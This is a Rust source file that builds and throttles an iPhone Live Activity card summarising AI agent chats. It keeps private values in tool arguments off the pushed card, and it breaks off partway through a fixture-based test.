//! The iPhone's one Live Activity card, built on the computer so the relay can
//! push it while iOS has suspended the app (Part 4 of the always-on voice plan).
//!
//! `build_card` is `buildCard` in apps/ios/Protocol/Sources/NekkoProtocol/LiveCard.swift
//! rule for rule: both run packages/shared/fixtures/live-card.json, so change
//! them together. A card goes out as ActivityKit's `ContentState`, so dates are
//! seconds since 2001-01-01 (the default `JSONDecoder` date form) and the size
//! guard counts bytes as Swift's `JSONEncoder` writes them.
//!
//! `Cards` keeps the card for the relay agent: what each chat's run is doing
//! (from its events), the chat list (titles, replies, watches), which level
//! each phone asked for (`card:set`) and when a phone last sent to a chat.

use serde_json::{Map, Value, json};
use std::collections::BTreeMap;

/// Unix time of 2001-01-01, where ActivityKit's dates count from.
pub const REFERENCE_DATE: f64 = 978_307_200.0;
pub const MAX_CHATS: usize = 8;
/// A finished chat is counted on the card this long (seconds).
pub const FINISHED_TAIL: f64 = 2.0 * 3600.0;
/// With nothing left working, waiting or watching, the card leaves this long
/// after the last finish; an error nobody has seen leads the card as long.
pub const DONE_TAIL: f64 = 15.0 * 60.0;
/// The encoded state's budget, under ActivityKit's 4 KB.
pub const MAX_BYTES: usize = 3500;
/// A row's title on the card, in characters.
pub const TITLE_LENGTH: usize = 40;

#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord)]
pub enum LiveLevel {
    None,
    Minimal,
    Standard,
    Detailed,
}

impl LiveLevel {
    pub fn parse(s: &str) -> Option<Self> {
        Some(match s {
            "none" => Self::None,
            "minimal" => Self::Minimal,
            "standard" => Self::Standard,
            "detailed" => Self::Detailed,
            _ => return None,
        })
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum LiveChatState {
    NeedsYou,
    Working,
    Watching,
    Done,
    Failed,
}

impl LiveChatState {
    /// A state from a newer computer reads as working, as on the phone.
    pub fn parse(s: &str) -> Self {
        match s {
            "needsYou" => Self::NeedsYou,
            "watching" => Self::Watching,
            "done" => Self::Done,
            "failed" => Self::Failed,
            _ => Self::Working,
        }
    }

    pub fn as_str(self) -> &'static str {
        match self {
            Self::NeedsYou => "needsYou",
            Self::Working => "working",
            Self::Watching => "watching",
            Self::Done => "done",
            Self::Failed => "failed",
        }
    }

    fn finished(self) -> bool {
        matches!(self, Self::Done | Self::Failed)
    }
}

#[derive(Debug, Clone, PartialEq)]
pub struct LiveChat {
    pub id: String,
    pub short: String,
    /// The chat's title for its row, at most `TITLE_LENGTH`; empty at Minimal.
    pub title: String,
    pub state: LiveChatState,
    pub step: String,
    pub reply: String,
    pub close_word: String,
    /// Seconds since 2001.
    pub finished_at: Option<f64>,
    pub started_at: Option<f64>,
    pub call_id: Option<String>,
    pub severity: Option<String>,
    /// The waiting call is an MCP tool, so the card offers "Always allow this
    /// tool" (decision 0054). Left out of the state when false.
    pub always_allow: bool,
    /// The app was opened after this error, so it no longer leads the card.
    /// Left out of the state when false.
    pub seen: bool,
}

impl LiveChat {
    /// Sort order on the card, which is the order its headline is picked in:
    /// needs you, an error nobody has seen yet, working, watching, done.
    fn rank(&self, now: f64) -> u8 {
        match self.state {
            LiveChatState::NeedsYou => 0,
            LiveChatState::Failed if !self.seen && self.finished_at.is_some_and(|at| now - at <= DONE_TAIL) => 1,
            LiveChatState::Working => 2,
            LiveChatState::Watching => 3,
            LiveChatState::Done => 4,
            LiveChatState::Failed => 5,
        }
    }
}

#[derive(Debug, Clone, PartialEq)]
pub struct LiveCardState {
    pub chats: Vec<LiveChat>,
    pub focus_id: Option<String>,
    pub more: usize,
    /// Full eligible-set totals by raw state, before clipping; absent on legacy pushes.
    pub counts: Option<BTreeMap<String, usize>>,
    pub listening: bool,
    pub heard: String,
}

fn text(v: &Value, k: &str) -> String {
    v.get(k).and_then(Value::as_str).unwrap_or("").to_string()
}

/// A date as Swift's `JSONEncoder` writes a `Date`: whole seconds without ".0".
fn date(t: f64) -> Value {
    if t.fract() == 0.0 && t.abs() < 9e15 { json!(t as i64) } else { json!(t) }
}

impl LiveChat {
    /// The tolerant read the phone does: anything but the id and state may be missing.
    pub fn from_value(v: &Value) -> Option<Self> {
        Some(Self {
            id: v.get("id")?.as_str()?.to_string(),
            state: LiveChatState::parse(v.get("state")?.as_str()?),
            short: text(v, "short"),
            title: text(v, "title"),
            step: text(v, "step"),
            reply: text(v, "reply"),
            close_word: text(v, "closeWord"),
            finished_at: v.get("finishedAt").and_then(Value::as_f64),
            started_at: v.get("startedAt").and_then(Value::as_f64),
            call_id: v.get("callId").and_then(Value::as_str).map(str::to_string),
            severity: v.get("severity").and_then(Value::as_str).map(str::to_string),
            always_allow: v.get("alwaysAllow").and_then(Value::as_bool).unwrap_or(false),
            seen: v.get("seen").and_then(Value::as_bool).unwrap_or(false),
        })
    }

    pub fn to_value(&self) -> Value {
        let mut o = Map::new();
        o.insert("id".into(), json!(self.id));
        o.insert("short".into(), json!(self.short));
        // Left out when empty, as the phone writes it, so a card without titles keeps its size.
        if !self.title.is_empty() {
            o.insert("title".into(), json!(self.title));
        }
        o.insert("state".into(), json!(self.state.as_str()));
        o.insert("step".into(), json!(self.step));
        o.insert("reply".into(), json!(self.reply));
        o.insert("closeWord".into(), json!(self.close_word));
        if let Some(t) = self.finished_at {
            o.insert("finishedAt".into(), date(t));
        }
        if let Some(t) = self.started_at {
            o.insert("startedAt".into(), date(t));
        }
        if let Some(c) = &self.call_id {
            o.insert("callId".into(), json!(c));
        }
        if let Some(s) = &self.severity {
            o.insert("severity".into(), json!(s));
        }
        if self.always_allow {
            o.insert("alwaysAllow".into(), json!(true));
        }
        if self.seen {
            o.insert("seen".into(), json!(true));
        }
        Value::Object(o)
    }
}

impl LiveCardState {
    pub fn from_value(v: &Value) -> Self {
        Self {
            chats: v
                .get("chats")
                .and_then(Value::as_array)
                .map(|a| a.iter().filter_map(LiveChat::from_value).collect())
                .unwrap_or_default(),
            focus_id: v.get("focusId").and_then(Value::as_str).map(str::to_string),
            counts: v.get("counts").filter(|v| !v.is_null()).and_then(|v| serde_json::from_value(v.clone()).ok()),
            more: v.get("more").and_then(Value::as_u64).unwrap_or(0) as usize,
            listening: v.get("listening").and_then(Value::as_bool).unwrap_or(false),
            heard: text(v, "heard"),
        }
    }

    pub fn to_value(&self) -> Value {
        let mut o = Map::new();
        o.insert("chats".into(), Value::Array(self.chats.iter().map(LiveChat::to_value).collect()));
        if let Some(f) = &self.focus_id {
            o.insert("focusId".into(), json!(f));
        }
        if let Some(counts) = &self.counts {
            o.insert("counts".into(), json!(counts));
        }
        o.insert("more".into(), json!(self.more));
        o.insert("listening".into(), json!(self.listening));
        o.insert("heard".into(), json!(self.heard));
        Value::Object(o)
    }
}

/// The state's size as Swift's `JSONEncoder` writes it, which escapes "/".
pub fn encoded_len(state: &LiveCardState) -> usize {
    let s = state.to_value().to_string();
    s.len() + s.matches('/').count()
}

/// `Transcript.oneLine`: whitespace runs collapsed to one space, at most `max`
/// characters ending in "…". shortcut: counts chars, Swift counts graphemes; an
/// emoji sequence near the cut can clip differently (harmless, both stay short).
pub fn one_line(s: &str, max: usize) -> String {
    let flat = s.split_whitespace().collect::<Vec<_>>().join(" ");
    if flat.chars().count() > max { flat.chars().take(max - 1).collect::<String>() + "…" } else { flat }
}

/// Builds the card from every chat, or `None` when there is nothing to show
/// (no chats left, or the level is None). `now` is seconds since 2001.
pub fn build_card(
    chats: &[LiveChat],
    previous: Option<&LiveCardState>,
    pinned_focus: Option<&str>,
    level: LiveLevel,
    now: f64,
) -> Option<LiveCardState> {
    if level == LiveLevel::None {
        return None;
    }
    let mut live: Vec<(usize, &LiveChat)> = chats
        .iter()
        .enumerate()
        .filter(|(_, c)| !c.state.finished() || c.finished_at.is_none_or(|at| now - at <= FINISHED_TAIL))
        .collect();
    // Most recent first within a state; ties keep the caller's order.
    live.sort_by(|(ia, a), (ib, b)| {
        let (ta, tb) = (a.finished_at.unwrap_or(f64::MIN), b.finished_at.unwrap_or(f64::MIN));
        a.rank(now).cmp(&b.rank(now)).then(tb.total_cmp(&ta)).then(ia.cmp(ib))
    });
    // All done: the card says so for a while, then leaves.
    let holds = |c: &LiveChat| !c.state.finished() || c.finished_at.is_some_and(|at| now - at <= DONE_TAIL);
    if !live.iter().any(|(_, c)| holds(c)) {
        return None;
    }
    let mut counts = BTreeMap::new();
    for (_, chat) in &live {
        *counts.entry(chat.state.as_str().to_string()).or_insert(0) += 1;
    }
    let mut kept: Vec<LiveChat> = live.iter().take(MAX_CHATS).map(|(_, c)| (*c).clone()).collect();
    let more = live.len() - kept.len();

    let mut before: Vec<(&str, LiveChatState)> = Vec::new();
    for c in previous.map(|p| p.chats.as_slice()).unwrap_or_default() {
        if !before.iter().any(|(id, _)| *id == c.id) {
            before.push((&c.id, c.state));
        }
    }
    let was = |id: &str| before.iter().find(|(b, _)| *b == id).map(|(_, s)| *s);
    let focus = previous.and_then(|_| {
        kept.iter().find(|c| c.state == LiveChatState::NeedsYou && was(&c.id) != Some(LiveChatState::NeedsYou))
    });
    let focus = focus.map(|c| c.id.clone());
    let pinned = pinned_focus.filter(|id| kept.iter().any(|c| c.id == *id)).map(str::to_string);

    for c in &mut kept {
        c.step = one_line(&c.step, 60);
        c.title = one_line(&c.title, TITLE_LENGTH);
        if level == LiveLevel::Minimal {
            c.short.clear();
            c.title.clear();
            c.step.clear();
        }
        if level != LiveLevel::Detailed {
            c.reply.clear();
        }
    }
    let focus_id = focus.or(pinned).unwrap_or_else(|| kept[0].id.clone());
    let mut card = LiveCardState {
        counts: Some(counts),
        chats: kept,
        focus_id: Some(focus_id),
        more,
        listening: previous.is_some_and(|p| p.listening),
        heard: previous.map(|p| p.heard.clone()).unwrap_or_default(),
    };
    // ActivityKit refuses a state over 4 KB: replies go first, then the last
    // chats move into "+N", never the focused one.
    if encoded_len(&card) > MAX_BYTES {
        for c in &mut card.chats {
            c.reply.clear();
        }
    }
    while encoded_len(&card) > MAX_BYTES {
        let Some(last) = card.chats.iter().rposition(|c| Some(&c.id) != card.focus_id.as_ref()) else { break };
        card.chats.remove(last);
        card.more += 1;
    }
    Some(card)
}

/// The first word, plus the second when both fit in 8 characters; a longer
/// first word is cut to 8 and ends in "…".
pub fn short_title(title: &str) -> String {
    let words: Vec<&str> = title.split_whitespace().collect();
    let Some(first) = words.first() else { return String::new() };
    let n = first.chars().count();
    if n > 8 {
        return first.chars().take(8).collect::<String>() + "…";
    }
    match words.get(1) {
        Some(second) if n + 1 + second.chars().count() <= 8 => format!("{first} {second}"),
        _ => first.to_string(),
    }
}

const CLOSE_WORDS: [&str; 5] = ["Looks good", "Cool", "Excellent", "Nice", "Perfect"];

/// "Got it" for a failure, else one of five words picked by FNV-1a of the id.
pub fn close_word(id: &str, failed: bool) -> &'static str {
    if failed {
        return "Got it";
    }
    let h = id.bytes().fold(2_166_136_261u32, |h, b| (h ^ u32::from(b)).wrapping_mul(16_777_619));
    CLOSE_WORDS[(h % 5) as usize]
}

/// Swift's `Character.isNewline`.
fn is_newline(c: char) -> bool {
    matches!(c, '\n' | '\r' | '\u{0B}' | '\u{0C}' | '\u{85}' | '\u{2028}' | '\u{2029}')
}

/// The card's reply line (Detailed): the first sentence of the agent's latest
/// reply, or its first line, at most 60 characters.
pub fn reply_line(text: &str) -> String {
    let t = text.trim();
    let mut end = t.len();
    let mut chars = t.char_indices().peekable();
    while let Some((i, c)) = chars.next() {
        if is_newline(c) {
            end = i;
            break;
        }
        if ".!?".contains(c) && chars.peek().is_none_or(|(_, n)| n.is_whitespace()) {
            end = i + c.len_utf8();
            break;
        }
    }
    let spaces = |c: char| c.is_whitespace() && !is_newline(c);
    let line = t[..end].trim_matches(spaces);
    if line.chars().count() > 60 {
        line.chars().take(59).collect::<String>().trim_matches(spaces).to_string() + "…"
    } else {
        line.to_string()
    }
}

/// The phone channel the relay agent answers itself: `card:set { level?, focus?, dismiss?, seen? }`.
pub const CARD_CHANNEL: &str = "card:set";
/// A new step waits this long after the last push (seconds); a chat changing
/// state, joining or leaving, or the focus moving goes at once.
pub const CARD_PUSH_GAP: f64 = 10.0;
/// A run with no event for this long no longer counts as working (as on the phone).
const QUIET_RUN: f64 = 30.0 * 60.0;
/// A run with no event for this long is forgotten (its end was never heard).
const FORGET_RUN: f64 = 12.0 * 3600.0;
/// How often the card is rebuilt with nothing new, so finished chats leave on time.
const RECHECK: f64 = 60.0;

/// What the events say about a chat's latest run.
#[derive(Debug, Clone)]
struct Run {
    started_at: f64,
    last_event_at: f64,
    step: String,
    needs_you: bool,
    call_id: Option<String>,
    severity: Option<String>,
    always_allow: bool,
    finished: Option<LiveChatState>,
    finished_at: Option<f64>,
}

/// A chat as the phone's list has it (`sessions:summaries`).
#[derive(Debug, Clone)]
struct Summary {
    id: String,
    title: String,
    reply: String,
    /// What will wake it once it has stopped: a watch, or only a background watcher of its Claude Code.
    watching: Option<&'static str>,
    /// The phone lists only top-level chats (no sub-agents, tasks or training runs).
    visible: bool,
}

/// The card for the relay agent: `card` / `card-start` frames for the relay,
/// which pushes them to each phone's Live Activity (packages/shared remote.ts).
#[derive(Default)]
pub struct Cards {
    /// The level each phone asked for (`card:set`); kept while it is away, as
    /// pushes are for a phone iOS has suspended.
    levels: std::collections::HashMap<String, LiveLevel>,
    runs: std::collections::HashMap<String, Run>,
    /// Nil until the chat list was read.
    summaries: Option<Vec<Summary>>,
    wants: bool,
    /// When a card that is up last asked for the list again (a watch may end, a chat be renamed or archived).
    listed_at: f64,
    /// Focus and dismissals are shared by every phone: they are one user's.
    dismissed: std::collections::HashSet<String>,
    pinned: Option<String>,
    /// Chats that began working before the chat list had them: a card starts
    /// once the list shows they are not a sub-agent's or a task's.
    starting: std::collections::HashSet<String>,
    /// When a phone last had the app open (`card:set { seen }`): errors before it are old news.
    seen_at: Option<f64>,
    /// The last card sent, `None` once none is up.
    sent: Option<LiveCardState>,
    sent_at: f64,
    pending: bool,
    checked_at: f64,
    /// A new relay connection: send the card again even if it did not change.
    resend: bool,
}

/// A chat the list has, for `finishes`.
pub(crate) struct Listed {
    pub visible: bool,
    pub watching: bool,
}

impl Run {
    /// Still going: a run waiting on the phone stays however long it waits
    /// (only FORGET_RUN ends it), any other goes quiet after QUIET_RUN.
    fn live(&self, now: f64) -> bool {
        self.finished.is_none() && (self.needs_you || now - self.last_event_at < QUIET_RUN)
    }
}

impl Cards {
    pub(crate) fn listed(&self, id: &str) -> Option<Listed> {
        let s = self.summaries.iter().flatten().find(|s| s.id == id)?;
        Some(Listed { visible: s.visible, watching: s.watching.is_some() })
    }

    pub(crate) fn is_running(&self, id: &str, now: f64) -> bool {
        self.runs.get(id).is_some_and(|r| r.live(now))
    }

    /// Whether any chat a phone lists (or one the list does not have yet) works or waits.
    pub(crate) fn any_running(&self, now: f64) -> bool {
        self.runs.iter().any(|(id, r)| r.live(now) && self.listed(id).is_none_or(|s| s.visible))
    }

    /// The highest level any phone asked for.
    pub fn level(&self) -> LiveLevel {
        self.levels.values().copied().max().unwrap_or(LiveLevel::None)
    }

    /// `card:set` from `device`: its level, the chat a chip tap brought up,
    /// a finished chat closed with the card's button, or the app was opened.
    pub fn set(&mut self, device: &str, args: &Value, now: f64) -> Vec<Value> {
        let a = args.get(0).unwrap_or(&Value::Null);
        match a.get("level").and_then(Value::as_str).and_then(LiveLevel::parse) {
            Some(LiveLevel::None) => {
                self.levels.remove(device);
            }
            Some(level) => {
                // A new level shows other text: read the list again; so does a list never read.
                self.wants |= self.levels.insert(device.to_string(), level) != Some(level) || self.summaries.is_none();
            }
            None => {}
        }
        if let Some(id) = a.get("focus").and_then(Value::as_str) {
            self.pinned = Some(id.to_string());
        }
        if let Some(id) = a.get("dismiss").and_then(Value::as_str) {
            if self.pinned.as_deref() == Some(id) {
                self.pinned = None;
            }
            self.dismissed.insert(id.to_string());
        }
        if a.get("seen").and_then(Value::as_bool) == Some(true) {
            self.seen_at = Some(now);
        }
        self.update(now, true, false)
    }

    /// A revoked phone.
    pub fn forget(&mut self, device: &str) {
        self.levels.remove(device);
    }

    /// The relay connection dropped: the next one gets the card again (at the next tick).
    pub fn reconnected(&mut self) {
        self.resend = true;
        self.checked_at = f64::MIN;
    }

    /// An `agent:event` (`onEvent` in RunActivities.swift).
    pub fn on_event(&mut self, e: &Value, now: f64) -> Vec<Value> {
        let (Some(sid), Some(ty)) = (e.get("sessionId").and_then(Value::as_str), e.get("type").and_then(Value::as_str))
        else {
            return Vec::new();
        };
        let sid = sid.to_string();
        let started = self.runs.get(&sid).is_none_or(|r| r.finished.is_some());
        match ty {
            "text" | "reasoning" => self.running(&sid, now, "Writing…".into(), None),
            "tool_call" => self.running(&sid, now, tool_label(&e["call"]), None),
            "tool_approval_required" => {
                let sev = e.get("severity").and_then(Value::as_str).filter(|s| matches!(*s, "high" | "medium"));
                let sev = sev.unwrap_or("low");
                // Only MCP tools offer "Always allow this tool" (`offersAlwaysAllow` on the phone).
                let mcp = e["call"]["name"].as_str().is_some_and(|n| n.starts_with("mcp__"));
                let call = e["call"]["id"].as_str().map(|id| (id.to_string(), sev.to_string(), mcp));
                // The verb only: what a gate asks about is what could carry data out.
                // A web task's prompt says its kind instead, in fixed words.
                let step = web_task_step(&e["webTask"]).map(str::to_string).unwrap_or_else(|| tool_verb(&e["call"]));
                self.running(&sid, now, step, Some(call))
            }
            "question" => {
                let q =
                    e.pointer("/request/questions/0/question").and_then(Value::as_str).unwrap_or("A question for you");
                self.running(&sid, now, q.to_string(), Some(None))
            }
            "tool_result" | "question_resolved" | "approval_resolved" => {
                self.running(&sid, now, "Working…".into(), None)
            }
            "done" => self.finish(&sid, now, LiveChatState::Done, "Finished"),
            "error" => {
                let msg = e.get("message").and_then(Value::as_str).unwrap_or("").to_lowercase();
                let stopped = msg == "stopped" || msg == "aborted";
                let (state, step) = if stopped {
                    (LiveChatState::Done, "Stopped")
                } else {
                    (LiveChatState::Failed, "Stopped with an error")
                };
                self.finish(&sid, now, state, step)
            }
            "session_meta" | "claude_code_background" => self.wants = true,
            _ => return Vec::new(),
        }
        let running = self.runs.get(&sid).is_some_and(|r| r.finished.is_none());
        let listed = self.listed(&sid);
        if listed.is_none() {
            self.wants = true;
        }
        if !running {
            self.starting.remove(&sid);
        } else if started && listed.is_none() {
            self.starting.insert(sid);
        }
        // Any chat the phone lists starts a card, whoever asked for the work.
        self.update(now, false, started && running && listed.is_some_and(|s| s.visible))
    }

    /// `needs`: `Some(call)` when it waits on the phone (an approval's call id, severity and
    /// whether it is an MCP tool, or a question).
    fn running(&mut self, sid: &str, now: f64, step: String, needs: Option<Option<(String, String, bool)>>) {
        let fresh = Run {
            started_at: now,
            last_event_at: now,
            step: String::new(),
            needs_you: false,
            call_id: None,
            severity: None,
            always_allow: false,
            finished: None,
            finished_at: None,
        };
        let run = self.runs.entry(sid.to_string()).or_insert_with(|| fresh.clone());
        if run.finished.is_some() {
            *run = fresh;
        }
        run.last_event_at = now;
        run.step = step;
        run.needs_you = needs.is_some();
        (run.call_id, run.severity, run.always_allow) =
            needs.flatten().map_or((None, None, false), |(c, s, mcp)| (Some(c), Some(s), mcp));
        self.dismissed.remove(sid);
    }

    fn finish(&mut self, sid: &str, now: f64, state: LiveChatState, step: &str) {
        let run = self.runs.entry(sid.to_string()).or_insert_with(|| Run {
            started_at: now,
            last_event_at: now,
            step: String::new(),
            needs_you: false,
            call_id: None,
            severity: None,
            always_allow: false,
            finished: None,
            finished_at: None,
        });
        run.last_event_at = now;
        run.finished = Some(state);
        run.finished_at = Some(now);
        run.step = step.to_string();
        run.needs_you = false;
        run.call_id = None;
        run.always_allow = false;
        // Its reply line changed.
        self.wants = true;
    }

    /// Whether to read the chat list now (once until `set_summaries`), and only
    /// while a phone wants a card.
    pub fn wants_summaries(&mut self) -> bool {
        let ask = self.wants && self.level() != LiveLevel::None;
        if ask {
            self.wants = false;
        }
        ask
    }

    /// The chat list (`sessions:summaries`) arrived.
    pub fn set_summaries(&mut self, list: &Value, now: f64) -> Vec<Value> {
        let mut rows: Vec<(f64, Summary)> = list
            .as_array()
            .into_iter()
            .flatten()
            .filter_map(|v| {
                let id = v.get("id")?.as_str()?.to_string();
                let has = |k: &str| v.get(k).is_some_and(|x| !x.is_null());
                let count = |k: &str| v.get(k).and_then(Value::as_f64).unwrap_or(0.0) > 0.0;
                let summary = Summary {
                    title: text(v, "title"),
                    reply: reply_line(v.get("lastReplyText").and_then(Value::as_str).unwrap_or("")),
                    watching: if count("activeWatchCount") {
                        Some("Watching PR…")
                    } else if count("backgroundWatchCount") {
                        Some("Watching…")
                    } else {
                        None
                    },
                    visible: !has("parentSessionId")
                        && !has("taskId")
                        && !has("trainingRunId")
                        && !crate::agent::api_run(v),
                    // Archived chats are off the card, as on the phone.
                    id,
                };
                let archived = v.get("archivedAt").and_then(Value::as_f64).is_some_and(|a| a != 0.0);
                Some((
                    v.get("updatedAt").and_then(Value::as_f64).unwrap_or(0.0),
                    Summary { visible: summary.visible && !archived, ..summary },
                ))
            })
            .collect();
        rows.sort_by(|a, b| b.0.total_cmp(&a.0));
        let list: Vec<Summary> = rows.into_iter().map(|(_, s)| s).collect();
        self.dismissed.retain(|id| list.iter().any(|s| s.id == *id));
        self.summaries = Some(list);
        self.listed_at = now;
        // The ones the list still lacks wait for the next.
        let waiting = std::mem::take(&mut self.starting);
        let (known, unknown): (Vec<_>, Vec<_>) = waiting.into_iter().partition(|id| self.listed(id).is_some());
        self.starting = unknown.into_iter().collect();
        let start = known.iter().any(|id| self.listed(id).is_some_and(|s| s.visible) && self.is_running(id, now));
        self.update(now, true, start)
    }

    /// A throttled update whose wait is over, or finished chats whose two hours are up.
    pub fn tick(&mut self, now: f64) -> Vec<Value> {
        if self.levels.is_empty() {
            return Vec::new();
        }
        if self.sent.is_some() && now - self.listed_at >= RECHECK {
            self.listed_at = now;
            self.wants = true;
        }
        let due = (self.pending && now - self.sent_at >= CARD_PUSH_GAP) || now - self.checked_at >= RECHECK;
        if due { self.update(now, false, false) } else { Vec::new() }
    }

    /// The chats as the phone lists them (`liveChats` in RunActivities.swift);
    /// a chat the list does not have yet shows as "Chat" until it is read.
    fn chats(&self, now: f64) -> Vec<LiveChat> {
        let known = self.summaries.as_deref().unwrap_or_default();
        let mut runs: Vec<(&String, &Run)> =
            self.runs.iter().filter(|(id, _)| !known.iter().any(|s| s.id == **id)).collect();
        runs.sort_by(|a, b| b.1.started_at.total_cmp(&a.1.started_at).then(a.0.cmp(b.0)));
        let unknown = runs.into_iter().map(|(id, _)| (id.as_str(), None));
        let listed = known.iter().filter(|s| s.visible).map(|s| (s.id.as_str(), Some(s)));
        unknown
            .chain(listed)
            .filter(|(id, _)| !self.dismissed.contains(*id))
            .filter_map(|(id, s)| {
                let run = self.runs.get(id);
                let live = run.filter(|r| r.live(now));
                let (state, step) = if let Some(live) = live {
                    (if live.needs_you { LiveChatState::NeedsYou } else { LiveChatState::Working }, live.step.clone())
                } else if let Some(step) = s.and_then(|s| s.watching) {
                    (LiveChatState::Watching, step.to_string())
                } else if let Some(r) = run.filter(|r| r.finished.is_some()) {
                    (r.finished?, r.step.clone())
                } else {
                    return None;
                };
                let title = s.map(|s| s.title.as_str()).filter(|t| !t.is_empty()).unwrap_or("Chat");
                let needs = state == LiveChatState::NeedsYou;
                Some(LiveChat {
                    id: id.to_string(),
                    short: short_title(title),
                    title: title.to_string(),
                    state,
                    step,
                    reply: s.map(|s| s.reply.clone()).unwrap_or_default(),
                    close_word: close_word(id, state == LiveChatState::Failed).to_string(),
                    finished_at: if state.finished() { run.and_then(|r| r.finished_at) } else { None },
                    started_at: live.map(|r| r.started_at),
                    call_id: if needs { live.and_then(|r| r.call_id.clone()) } else { None },
                    severity: if needs { live.and_then(|r| r.severity.clone()) } else { None },
                    always_allow: needs && live.is_some_and(|r| r.always_allow),
                    seen: state == LiveChatState::Failed
                        && self.seen_at.zip(run.and_then(|r| r.finished_at)).is_some_and(|(seen, at)| at <= seen),
                })
            })
            .collect()
    }

    /// Rebuilds the card and says what to send: nothing when it did not change
    /// or a new step must wait; `card` (an empty one ends it); `card-start`
    /// when `start` (the relay starts one only on a phone with none up).
    fn update(&mut self, now: f64, urgent: bool, start: bool) -> Vec<Value> {
        self.runs.retain(|_, r| {
            r.finished_at.is_none_or(|at| now - at <= FINISHED_TAIL) && now - r.last_event_at <= FORGET_RUN
        });
        self.starting.retain(|id| self.runs.contains_key(id));
        self.checked_at = now;
        let level = self.level();
        if level == LiveLevel::None {
            self.sent = None;
            self.pending = false;
            return Vec::new();
        }
        let state = build_card(&self.chats(now), self.sent.as_ref(), self.pinned.as_deref(), level, now);
        if let Some(s) = &state
            && s.focus_id != self.pinned
        {
            self.pinned = None;
        }
        let resend = std::mem::take(&mut self.resend);
        let Some(state) = state else {
            self.pending = false;
            return match self.sent.take() {
                Some(_) => vec![json!({ "type": "card", "state": LiveCardState::empty().to_value() })],
                None => Vec::new(),
            };
        };
        let prev = self.sent.as_ref();
        if prev == Some(&state) && !start && !resend {
            self.pending = false;
            return Vec::new();
        }
        let shape = |s: &LiveCardState| -> Vec<(String, LiveChatState, Option<String>)> {
            s.chats.iter().map(|c| (c.id.clone(), c.state, c.call_id.clone())).collect()
        };
        let at_once = urgent
            || start
            || resend
            || prev
                .is_none_or(|p| shape(p) != shape(&state) || p.focus_id != state.focus_id || p.counts != state.counts);
        if !at_once && now - self.sent_at < CARD_PUSH_GAP {
            self.pending = true;
            return Vec::new();
        }
        let frame = json!({ "type": if start { "card-start" } else { "card" }, "state": state.to_value() });
        self.sent = Some(state);
        self.sent_at = now;
        self.pending = false;
        vec![frame]
    }
}

impl LiveCardState {
    pub fn empty() -> Self {
        Self {
            chats: Vec::new(),
            focus_id: None,
            more: 0,
            counts: Some(BTreeMap::new()),
            listening: false,
            heard: String::new(),
        }
    }
}

const TOOL_KEYS: [&str; 9] = ["command", "path", "file_path", "pattern", "query", "url", "name", "prompt", "task"];

/// What a web task's prompt is waiting on (spec/agents/web-tasks.md), for the
/// card: the kind of step in fixed words. Never the site, the amount, the
/// file or the goal, which the prompt's detail also carries: the card reaches
/// the relay and the push service as plain text.
pub fn web_task_step(detail: &Value) -> Option<&'static str> {
    Some(match detail.get("kind").and_then(Value::as_str)? {
        "task" => "Start a web task",
        "download" => "Save a file",
        "sign_in" => "Sign in on your computer",
        "stop" => match detail.get("stop").and_then(Value::as_str)? {
            "pay" => "Spend money",
            "password" => "Type a password",
            "send" => "Send or post",
            "delete" => "Delete or cancel",
            "script" => "Run a script in a page",
            "site" => "Use another site",
            _ => return None,
        },
        _ => return None,
    })
}

/// `Transcript.toolVerb`: what a tool call does, without what it acts on.
pub fn tool_verb(call: &Value) -> String {
    let name = call.get("name").and_then(Value::as_str).unwrap_or("");
    match name {
        "read_file" => "Read",
        "write_file" => "Write",
        "edit_file" => "Edit",
        "list_dir" => "List",
        "glob" => "Find",
        "grep" => "Search",
        "bash" => "Run",
        "web_fetch" => "Fetch",
        "web_search" => "Search the web for",
        "spawn_agent" => "Delegate",
        "ask_user" => "Ask",
        "agent_watch" => "Watch",
        "simulator" => "Simulator",
        "request_system_permission" => "Ask to control",
        other => return other.replace('_', " "),
    }
    .to_string()
}

/// A working step's label: the verb and the file, command or query it acts
/// on (`Transcript.toolLabel`), or the verb alone when that detail carries a
/// value the Privacy Shield recognises. The card reaches the relay and
/// Apple's push service as plain text (docs/REMOTE.md), so a key, card or ID
/// number in a call's arguments must not ride along (decision 0065). A call
/// waiting on an approval gets `tool_verb` instead: the gates ask about calls
/// that would carry data out, so their arguments never go on the card.
pub fn tool_label(call: &Value) -> String {
    let verb = tool_verb(call);
    let detail =
        TOOL_KEYS.iter().filter_map(|k| call.get("input")?.get(*k)?.as_str().map(str::trim)).find(|d| !d.is_empty());
    match detail {
        Some(d) if !carries_private_value(d) => format!("{verb} {}", one_line(d, 80)),
        _ => verb,
    }
}

/// Whether `text`, or its percent-decoded form (a value in an address), holds
/// a key, password, card, ID number, email address or phone number. Not the
/// account name in a path (most file paths carry it) or an IP address (a
/// host). The user's private terms live in the computer's settings, which the
/// card builder does not read: a call carrying one asks (decision 0065), and
/// so shows only its verb.
fn carries_private_value(text: &str) -> bool {
    let counts = |k: nekko_privacy::Kind| !matches!(k, nekko_privacy::Kind::User | nekko_privacy::Kind::Ip);
    [text.to_string(), percent_decode(text)].iter().any(|t| !nekko_privacy::scan(t, &counts, &[], &[]).is_empty())
}

fn percent_decode(s: &str) -> String {
    let b = s.as_bytes();
    let mut out = Vec::with_capacity(b.len());
    let mut i = 0;
    while i < b.len() {
        let hex = |c: u8| (c as char).to_digit(16);
        match (b[i], b.get(i + 1).copied().and_then(hex), b.get(i + 2).copied().and_then(hex)) {
            (b'%', Some(h), Some(l)) => {
                out.push((h * 16 + l) as u8);
                i += 3;
            }
            (c, _, _) => {
                out.push(c);
                i += 1;
            }
        }
    }
    String::from_utf8_lossy(&out).into_owned()
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::{Value, json};

    fn fixture() -> Value {
        serde_json::from_str(include_str!("../../../packages/shared/fixtures/live-card.json")).unwrap()
    }

    /// The rules the iPhone runs (`buildCard` in LiveCard.swift), from the shared
    /// fixture both read (packages/shared/fixtures/live-card.json).
    #[test]
    fn the_shared_fixture() {
        let f = fixture();
        let now = f["now"].as_f64().unwrap();
        let builds = f["build"].as_array().unwrap();
        assert!(builds.len() >= 20);
        for c in builds {
            let name = c["name"].as_str().unwrap();
            let chats: Vec<LiveChat> = c["chats"].as_array().unwrap().iter().filter_map(LiveChat::from_value).collect();
            let previous = c.get("previous").map(LiveCardState::from_value);
            let level = LiveLevel::parse(c["level"].as_str().unwrap()).unwrap();
